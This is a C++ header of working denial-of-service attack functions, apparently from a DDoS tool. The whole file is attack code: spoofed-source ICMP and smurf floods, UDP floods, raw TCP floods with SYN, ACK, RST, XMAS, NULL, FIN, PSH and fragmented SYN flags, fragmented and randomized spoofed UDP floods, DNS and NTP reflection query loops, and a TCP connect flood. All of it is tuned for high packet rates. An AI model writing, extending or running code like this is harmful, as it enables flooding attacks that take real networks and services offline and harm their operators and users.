#pragma once
#include "packet.hpp"
#include "utils.hpp"
#include <sys/socket.h>
#include <netinet/in.h>
#include <unistd.h>
#include <vector>
#include <cstring>
#include <thread>

// ==================== L3 ====================
inline void icmp_flood(const std::string& ip, int time_sec, long long rps, int tid) {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) return;
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    int sndbuf = 128 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    uint32_t dst;
    inet_pton(AF_INET, ip.c_str(), &dst);
    const int BATCH = 512, PSIZE = 1024;
    const int HDR = sizeof(iphdr_t) + sizeof(icmphdr_t) + PSIZE;
    std::vector<std::vector<uint8_t>> bufs(BATCH, std::vector<uint8_t>(HDR));
    std::vector<mmsghdr> msgs(BATCH);
    std::vector<iovec> iovs(BATCH);
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_addr.s_addr = dst;
    for (int i = 0; i < BATCH; i++) {
        iovs[i].iov_base = bufs[i].data(); iovs[i].iov_len = HDR;
        msgs[i].msg_hdr.msg_name = &target;
        msgs[i].msg_hdr.msg_namelen = sizeof(target);
        msgs[i].msg_hdr.msg_iov = &iovs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
        msgs[i].msg_hdr.msg_control = nullptr;
        msgs[i].msg_hdr.msg_controllen = 0;
        msgs[i].msg_hdr.msg_flags = 0;
        msgs[i].msg_len = 0;
    }
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        for (int i = 0; i < BATCH; i++) {
            uint32_t src = rnd32();
            auto* iph = (iphdr_t*)bufs[i].data();
            auto* icmph = (icmphdr_t*)(bufs[i].data() + sizeof(iphdr_t));
            uint8_t* data = bufs[i].data() + sizeof(iphdr_t) + sizeof(icmphdr_t);
            for (int k = 0; k < PSIZE; k++) data[k] = (uint8_t)g_rng();
            build_ip(iph, src, dst, IPPROTO_ICMP, sizeof(icmphdr_t) + PSIZE, 64);
            icmph->type = 8; icmph->code = 0;
            icmph->id = htons(rnd16()); icmph->seq = htons(rnd16());
            icmph->check = csum(icmph, sizeof(icmphdr_t) + PSIZE);
        }
        sendmmsg(sock, msgs.data(), BATCH, 0);
        wsent += BATCH;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
    close(sock);
}

inline void icmp_smurf(const std::string& ip, int time_sec, long long rps, int tid) {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) return;
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    int sndbuf = 128 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    uint32_t dst;
    inet_pton(AF_INET, ip.c_str(), &dst);
    const int BATCH = 512, PSIZE = 512;
    const int HDR = sizeof(iphdr_t) + sizeof(icmphdr_t) + PSIZE;
    std::vector<std::vector<uint8_t>> bufs(BATCH, std::vector<uint8_t>(HDR));
    std::vector<mmsghdr> msgs(BATCH);
    std::vector<iovec> iovs(BATCH);
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_addr.s_addr = dst;
    for (int i = 0; i < BATCH; i++) {
        iovs[i].iov_base = bufs[i].data(); iovs[i].iov_len = HDR;
        msgs[i].msg_hdr.msg_name = &target;
        msgs[i].msg_hdr.msg_namelen = sizeof(target);
        msgs[i].msg_hdr.msg_iov = &iovs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
        msgs[i].msg_hdr.msg_control = nullptr;
        msgs[i].msg_hdr.msg_controllen = 0;
        msgs[i].msg_hdr.msg_flags = 0;
        msgs[i].msg_len = 0;
    }
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        for (int i = 0; i < BATCH; i++) {
            auto* iph = (iphdr_t*)bufs[i].data();
            auto* icmph = (icmphdr_t*)(bufs[i].data() + sizeof(iphdr_t));
            uint8_t* data = bufs[i].data() + sizeof(iphdr_t) + sizeof(icmphdr_t);
            for (int k = 0; k < PSIZE; k++) data[k] = (uint8_t)g_rng();
            build_ip(iph, dst, dst, IPPROTO_ICMP, sizeof(icmphdr_t) + PSIZE, 64);
            icmph->type = 8; icmph->code = 0;
            icmph->id = htons(rnd16()); icmph->seq = htons(rnd16());
            icmph->check = csum(icmph, sizeof(icmphdr_t) + PSIZE);
        }
        sendmmsg(sock, msgs.data(), BATCH, 0);
        wsent += BATCH;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
    close(sock);
}

// ==================== L4 ====================
inline void udp_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) return;
    int sndbuf = 128 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_port   = htons(port ? port : 80);
    inet_pton(AF_INET, ip.c_str(), &target.sin_addr);
    const int BATCH = 1024, PSIZE = 1472;
    std::vector<uint8_t> payload(PSIZE);
    for (auto& b : payload) b = (uint8_t)g_rng();
    std::vector<mmsghdr> msgs(BATCH);
    std::vector<iovec>   iovs(BATCH);
    for (int i = 0; i < BATCH; i++) {
        iovs[i].iov_base = payload.data(); iovs[i].iov_len = PSIZE;
        msgs[i].msg_hdr.msg_name = &target;
        msgs[i].msg_hdr.msg_namelen = sizeof(target);
        msgs[i].msg_hdr.msg_iov = &iovs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
        msgs[i].msg_hdr.msg_control = nullptr;
        msgs[i].msg_hdr.msg_controllen = 0;
        msgs[i].msg_hdr.msg_flags = 0;
        msgs[i].msg_len = 0;
    }
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        payload[0] = (uint8_t)g_rng();
        sendmmsg(sock, msgs.data(), BATCH, 0);
        wsent += BATCH;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
    close(sock);
}

inline void tcp_flood_flags(const std::string& ip, int port, int time_sec, long long rps,
                            int tid, uint8_t flags, bool fragment = false) {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) return;
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    int sndbuf = 128 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    uint32_t dst;
    inet_pton(AF_INET, ip.c_str(), &dst);
    const int BATCH = 512;
    const int HDR = sizeof(iphdr_t) + sizeof(tcphdr_t);
    std::vector<std::vector<uint8_t>> bufs(BATCH, std::vector<uint8_t>(HDR));
    std::vector<mmsghdr> msgs(BATCH);
    std::vector<iovec> iovs(BATCH);
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_addr.s_addr = dst;
    for (int i = 0; i < BATCH; i++) {
        iovs[i].iov_base = bufs[i].data(); iovs[i].iov_len = HDR;
        msgs[i].msg_hdr.msg_name = &target;
        msgs[i].msg_hdr.msg_namelen = sizeof(target);
        msgs[i].msg_hdr.msg_iov = &iovs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
        msgs[i].msg_hdr.msg_control = nullptr;
        msgs[i].msg_hdr.msg_controllen = 0;
        msgs[i].msg_hdr.msg_flags = 0;
        msgs[i].msg_len = 0;
    }
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        for (int i = 0; i < BATCH; i++) {
            uint32_t src = rnd32();
            auto* iph = (iphdr_t*)bufs[i].data();
            auto* tcph = (tcphdr_t*)(bufs[i].data() + sizeof(iphdr_t));
            uint8_t ttl = 32 + (rnd16() % 200);
            build_ip(iph, src, dst, IPPROTO_TCP, sizeof(tcphdr_t), ttl);
            if (fragment) iph->frag_off = htons(0x2000);
            memset(tcph, 0, sizeof(tcphdr_t));
            tcph->sport = htons(rnd_port());
            tcph->dport = htons(port ? port : 80);
            tcph->seq = htonl(rnd32());
            tcph->off_res = (5 << 4);
            tcph->flags = flags;
            tcph->window = htons(65535);
            pseudo_header ph{};
            ph.src = src; ph.dst = dst; ph.zero = 0;
            ph.proto = IPPROTO_TCP; ph.len = htons(sizeof(tcphdr_t));
            std::vector<uint8_t> cb(sizeof(ph) + sizeof(tcphdr_t));
            memcpy(cb.data(), &ph, sizeof(ph));
            memcpy(cb.data() + sizeof(ph), tcph, sizeof(tcphdr_t));
            tcph->check = csum(cb.data(), cb.size());
        }
        sendmmsg(sock, msgs.data(), BATCH, 0);
        wsent += BATCH;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
    close(sock);
}

inline void tcp_syn_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    tcp_flood_flags(ip, port, time_sec, rps, tid, 0x02, false);
}
inline void tcp_ack_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    tcp_flood_flags(ip, port, time_sec, rps, tid, 0x10, false);
}
inline void tcp_rst_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    tcp_flood_flags(ip, port, time_sec, rps, tid, 0x04, false);
}
inline void tcp_xmas_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    tcp_flood_flags(ip, port, time_sec, rps, tid, 0x29, false);
}
inline void tcp_null_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    tcp_flood_flags(ip, port, time_sec, rps, tid, 0x00, false);
}
inline void tcp_syn_frag(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    tcp_flood_flags(ip, port, time_sec, rps, tid, 0x02, true);
}
inline void tcp_fin_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    tcp_flood_flags(ip, port, time_sec, rps, tid, 0x01, false);
}
inline void tcp_psh_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    tcp_flood_flags(ip, port, time_sec, rps, tid, 0x08, false);
}

inline void udp_bypass(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) return;
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    int sndbuf = 128 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    uint32_t dst;
    inet_pton(AF_INET, ip.c_str(), &dst);
    const int BATCH = 512, PSIZE = 1024;
    const int HDR = sizeof(iphdr_t) + sizeof(udphdr_t) + PSIZE;
    std::vector<std::vector<uint8_t>> bufs(BATCH, std::vector<uint8_t>(HDR));
    std::vector<mmsghdr> msgs(BATCH);
    std::vector<iovec> iovs(BATCH);
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_addr.s_addr = dst;
    for (int i = 0; i < BATCH; i++) {
        iovs[i].iov_base = bufs[i].data(); iovs[i].iov_len = HDR;
        msgs[i].msg_hdr.msg_name = &target;
        msgs[i].msg_hdr.msg_namelen = sizeof(target);
        msgs[i].msg_hdr.msg_iov = &iovs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
        msgs[i].msg_hdr.msg_control = nullptr;
        msgs[i].msg_hdr.msg_controllen = 0;
        msgs[i].msg_hdr.msg_flags = 0;
        msgs[i].msg_len = 0;
    }
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        for (int i = 0; i < BATCH; i++) {
            uint32_t src = rnd32();
            auto* iph = (iphdr_t*)bufs[i].data();
            auto* udph = (udphdr_t*)(bufs[i].data() + sizeof(iphdr_t));
            uint8_t* data = bufs[i].data() + sizeof(iphdr_t) + sizeof(udphdr_t);
            for (int k = 0; k < PSIZE; k++) data[k] = (uint8_t)g_rng();
            build_ip(iph, src, dst, IPPROTO_UDP, sizeof(udphdr_t) + PSIZE, 64);
            iph->frag_off = htons(0x2000);
            udph->sport = htons(rnd_port());
            udph->dport = htons(port ? port : 80);
            udph->len = htons(sizeof(udphdr_t) + PSIZE);
            udph->check = 0;
        }
        sendmmsg(sock, msgs.data(), BATCH, 0);
        wsent += BATCH;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
    close(sock);
}

inline void udp_amp_dns(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) return;
    int sndbuf = 128 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_port   = htons(port ? port : 53);
    inet_pton(AF_INET, ip.c_str(), &target.sin_addr);
    uint8_t query[] = {
        0xAB, 0xCD, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x06, 'g','o','o','g','l','e', 0x03, 'c','o','m', 0x00,
        0x00, 0xFF, 0x00, 0x01
    };
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        for (int i = 0; i < 200; i++) {
            sendto(sock, query, sizeof(query), 0, (sockaddr*)&target, sizeof(target));
            wsent++;
        }
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
    close(sock);
}

inline void udp_amp_ntp(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) return;
    int sndbuf = 128 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_port   = htons(port ? port : 123);
    inet_pton(AF_INET, ip.c_str(), &target.sin_addr);
    uint8_t ntp_req[48] = {0};
    ntp_req[0] = 0x1B;
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        for (int i = 0; i < 200; i++) {
            sendto(sock, ntp_req, sizeof(ntp_req), 0, (sockaddr*)&target, sizeof(target));
            wsent++;
        }
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
    close(sock);
}

inline void tcp_connect_flood(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_port = htons(port ? port : 80);
    inet_pton(AF_INET, ip.c_str(), &target.sin_addr);
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        int s = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK, 0);
        if (s < 0) break;
        connect(s, (sockaddr*)&target, sizeof(target));
        close(s);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// UDP RAW com spoof de porta e payload aleatório variável
inline void udp_raw_spoof(const std::string& ip, int port, int time_sec, long long rps, int tid) {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) return;
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    int sndbuf = 128 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    uint32_t dst;
    inet_pton(AF_INET, ip.c_str(), &dst);
    sockaddr_in target{};
    target.sin_family = AF_INET;
    target.sin_addr.s_addr = dst;
    const int BATCH = 512;
    std::vector<std::vector<uint8_t>> bufs(BATCH);
    std::vector<mmsghdr> msgs(BATCH);
    std::vector<iovec> iovs(BATCH);
    for (int i = 0; i < BATCH; i++) {
        iovs[i].iov_base = nullptr;
        msgs[i].msg_hdr.msg_name = &target;
        msgs[i].msg_hdr.msg_namelen = sizeof(target);
        msgs[i].msg_hdr.msg_iov = &iovs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
        msgs[i].msg_hdr.msg_control = nullptr;
        msgs[i].msg_hdr.msg_controllen = 0;
        msgs[i].msg_hdr.msg_flags = 0;
        msgs[i].msg_len = 0;
    }
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        for (int i = 0; i < BATCH; i++) {
            int psize = 64 + (rnd16() % 1400);
            int hdr = sizeof(iphdr_t) + sizeof(udphdr_t) + psize;
            bufs[i].resize(hdr);
            uint32_t src = rnd32();
            auto* iph = (iphdr_t*)bufs[i].data();
            auto* udph = (udphdr_t*)(bufs[i].data() + sizeof(iphdr_t));
            uint8_t* data = bufs[i].data() + sizeof(iphdr_t) + sizeof(udphdr_t);
            for (int k = 0; k < psize; k++) data[k] = (uint8_t)g_rng();
            build_ip(iph, src, dst, IPPROTO_UDP, sizeof(udphdr_t) + psize, 64);
            udph->sport = htons(rnd_port());
            udph->dport = htons(port ? port : 80);
            udph->len = htons(sizeof(udphdr_t) + psize);
            udph->check = 0;
            iovs[i].iov_base = bufs[i].data();
            iovs[i].iov_len = hdr;
        }
        sendmmsg(sock, msgs.data(), BATCH, 0);
        wsent += BATCH;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
    close(sock);
}
